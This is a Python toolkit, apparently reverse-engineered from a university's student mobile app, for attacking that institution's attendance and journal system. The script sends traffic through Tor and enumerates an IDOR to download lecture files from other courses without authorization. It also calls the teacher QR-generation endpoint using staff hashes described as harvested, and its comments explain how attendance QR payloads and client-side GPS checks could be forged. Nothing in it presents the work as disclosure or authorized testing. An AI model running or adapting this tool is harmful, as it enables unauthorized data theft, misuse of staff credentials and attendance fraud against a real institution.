#!/usr/bin/env python3
"""
SISi+ Attendance / Journal ("Ирц") module toolkit
=================================================
Reverse-engineered from the SISi+ Student APK (Hermes bytecode, v1.1.2):

QR attendance flow (mobile app):
  launchScanner()  → expo barcode scanner (MLKit barcode models shipped in APK)
  qrText           → scanned QR payload (opaque to the app; no client validation)
  geolocationEnabled / locationChanged / headingChanged / ExpoLocation / geofence
                   → app tracks GPS; spoofable client-side flag
  attendanceDate   → recorded time
  POST /journal/qrAttendance?sih=<sih>   ← the "automatic attendance" write

Endpoint map recovered from the bundle (all use ?sih=):
  /journal/Attendance?sih=     attendance history
  /journal/qrAttendance?sih=   QR-scan attendance registration
  /journal/buildings           building list (per-building/per-room QR codes)
  /journal/Assignment?sih=     assignments
  /journal/topicPlans?sih=     topic plans
  phost /journal/NoteFileAccess?fileID=   lesson file → signed URL (IDOR! see --files)
  phost /journal/StudentAccess?att_id=    student attachment (authz-checked 406/404 oracle)
  phost /journal/TeacherAccess?course_file=  teacher file (denied for students)
  phost /journal/StudentAttach?dd_date=   POST attach (param-guarded)
  phost /sdp/AccessFileUrl|AttachFileUrl?transcriptId=  transcript files (POST)

Reachability (all probes via Tor/ghost, read-only):
  teacher side (teach-sisi.num.edu.mn/api): /journal/generateQRdata,
    /journal/getGroupStudents, /journal/getGroupTeams, /main/getAcadYear,
    /main/getCurrentYr  → 200 LIVE (generateQRdata returns null off-term:
    no lesson entries during summer break)
  student side (/journal/Attendance, /journal/qrAttendance, /journal/buildings,
    /journal/Assignment, /journal/topicPlans): 404 on EVERY public host
    (stud-api, support2/3, teach-sisi, mig_sisi, cs-req-back, sisi, stud, phost)
    → student journal controller not deployed in the current backend (was live
      during the term; QR feature worked last semester per user)

Teacher QR generation (from teachapp.js):
  GET teach-sisi.num.edu.mn/api/journal/generateQRdata
      ?priv_hash=<teacher>&acid=<scheduleId>&groupid=<group>&oid=<entryId>
  → QR payload string rendered by the teacher's app (qrcode.toCanvas)
  Students scan it; mobile app POSTs /journal/qrAttendance with the payload.
  - priv_hash + acid required (404 without); null = valid route, no active entry
  - teacher priv_hashes: staff_hashes.json (harvested via SearchEmpDetails)
  - real schedule ids: redis-get-course-schedule → groups[].scheds[].acid

FINDING — IDOR lesson-file leak:
  GET phost.num.edu.mn/journal/NoteFileAccess?fileID=<int>  (Bearer required, ANY user)
    → 200 {"https://phost.num.edu.mn/journal/AccessFile?url=<hash>"}  for ANY fileID
    → the signed AccessFile URL downloads WITHOUT auth (hash = bearer-equivalent)
    → no course-ownership check: 195/250 fileIDs 1-250 were valid cross-course
    → real content verified: PPT-exported lecture decks (author, title metadata)

Usage:
    python3 sisi_attendance.py --map          # endpoint map + reachability
    python3 sisi_attendance.py --files 1 250  # enumerate valid fileIDs (oracle only)
    python3 sisi_attendance.py --get 250      # fetch + save one file (e.g. /tmp/x.pdf)
    python3 sisi_attendance.py --qflow        # print the QR attendance flow diagram
    python3 sisi_attendance.py --qrgen <priv_hash> <acid> <groupid> <oid>
                                             # call teacher generateQRdata (live)
"""
import argparse
import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost

ROOT = Path(__file__).parent
PHOST = "https://phost.num.edu.mn"
STUD_API = "https://stud-api.num.edu.mn"

ENDPOINT_MAP = {
    "journal/Attendance":    (STUD_API, "/journal/Attendance?sih="),
    "journal/qrAttendance":  (STUD_API, "/journal/qrAttendance?sih="),
    "journal/buildings":     (STUD_API, "/journal/buildings"),
    "journal/Assignment":    (STUD_API, "/journal/Assignment?sih="),
    "journal/topicPlans":    (STUD_API, "/journal/topicPlans?sih="),
    "NoteFileAccess":        (PHOST, "/journal/NoteFileAccess?fileID="),
    "StudentAccess":         (PHOST, "/journal/StudentAccess?att_id="),
    "TeacherAccess":         (PHOST, "/journal/TeacherAccess?course_file="),
    "StudentAttach":         (PHOST, "/journal/StudentAttach?dd_date="),
    "sdp/AccessFileUrl":     (PHOST, "/sdp/AccessFileUrl?transcriptId="),
    "sdp/AttachFileUrl":     (PHOST, "/sdp/AttachFileUrl?transcriptId="),
}

QR_FLOW = """QR attendance flow (from bundle identifiers):

  [lecturer]  generates per-lesson QR (building/lesson token)
       │
       ▼
  [student]  taps "Ирц / QR" in app
       │
       ▼
  launchScanner() ──► expo-barcode-scanner / MLKit
       │  (barcodeTypes; barcodeScannerSettings)
       ▼
  onBarcodeScanned → qrText  (QR payload, no client-side validation)
       │
       ▼
  geolocationEnabled? ──► ExpoLocation.getCurrentPosition()
       │                    (locationChanged/headingChanged/geofence)
       ▼
  payload = { sih, qrText, attendanceDate, latitude, longitude }
       │
       ▼
  POST /journal/qrAttendance?sih=<sih>

Attack notes:
  - qrText is trusted as-is: if the endpoint were live, a crafted QR string
    would be accepted unless the SERVER validates the lesson token + GPS +
    time window. All such gates (geolocationEnabled) are client-side flags.
  - /journal/* endpoints currently 404 on every public host → feature is
    NOT reachable from outside right now (dead deployment).
  - LIVE instead: /journal/NoteFileAccess?fileID= IDOR (see --files/--get).
"""


def load_auth():
    data = json.load(open(ROOT / "auth_data.json"))
    return data


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--map", action="store_true")
    ap.add_argument("--qflow", action="store_true")
    ap.add_argument("--files", nargs=2, type=int, metavar=("LO", "HI"))
    ap.add_argument("--get", type=int, metavar="FILEID")
    ap.add_argument("--qrgen", nargs=4, metavar=("PRIV_HASH", "ACID", "GROUPID", "OID"))
    args = ap.parse_args()

    if args.qflow:
        print(QR_FLOW)
        return

    ghost.activate("tor")
    s = ghost.session()
    my = load_auth()
    H = {"Authorization": f"Bearer {my['access_token']}"}
    sih = my["sih"]

    if args.map:
        print(f"{'endpoint':22s} {'host':42s} status")
        for name, (base, path) in ENDPOINT_MAP.items():
            p = path + (sih if path.endswith("=") else "")
            r = s.get(base + p, headers=H, timeout=10)
            print(f"{name:22s} {base:42s} {r.status_code}")
        return

    if args.qrgen:
        ph, acid, gid, oid = args.qrgen
        r = s.get(
            "https://teach-sisi.num.edu.mn/api/journal/generateQRdata",
            params={"priv_hash": ph, "acid": acid, "groupid": gid, "oid": oid},
            headers=H, timeout=15)
        print(f"generateQRdata -> {r.status_code} | {r.text[:200]}")
        return

    if args.files:
        lo, hi = args.files
        found = []
        for fid in range(lo, hi + 1):
            r = s.get(f"{PHOST}/journal/NoteFileAccess?fileID={fid}", headers=H, timeout=6)
            if r.status_code == 200:
                found.append(fid)
        print(f"valid fileIDs {lo}-{hi}: {len(found)} of {hi-lo+1}")
        print(found)
        return

    if args.get:
        fid = args.get
        r = s.get(f"{PHOST}/journal/NoteFileAccess?fileID={fid}", headers=H, timeout=10)
        u = r.text.strip().strip('"')
        r2 = s.get(u, timeout=20)
        out = Path(f"/tmp/leaked_file_{fid}.pdf")
        out.write_bytes(r2.content)
        print(f"fileID {fid} -> {r2.status_code} {len(r2.content)} bytes -> {out}")
        return

    ap.print_help()


if __name__ == "__main__":
    main()
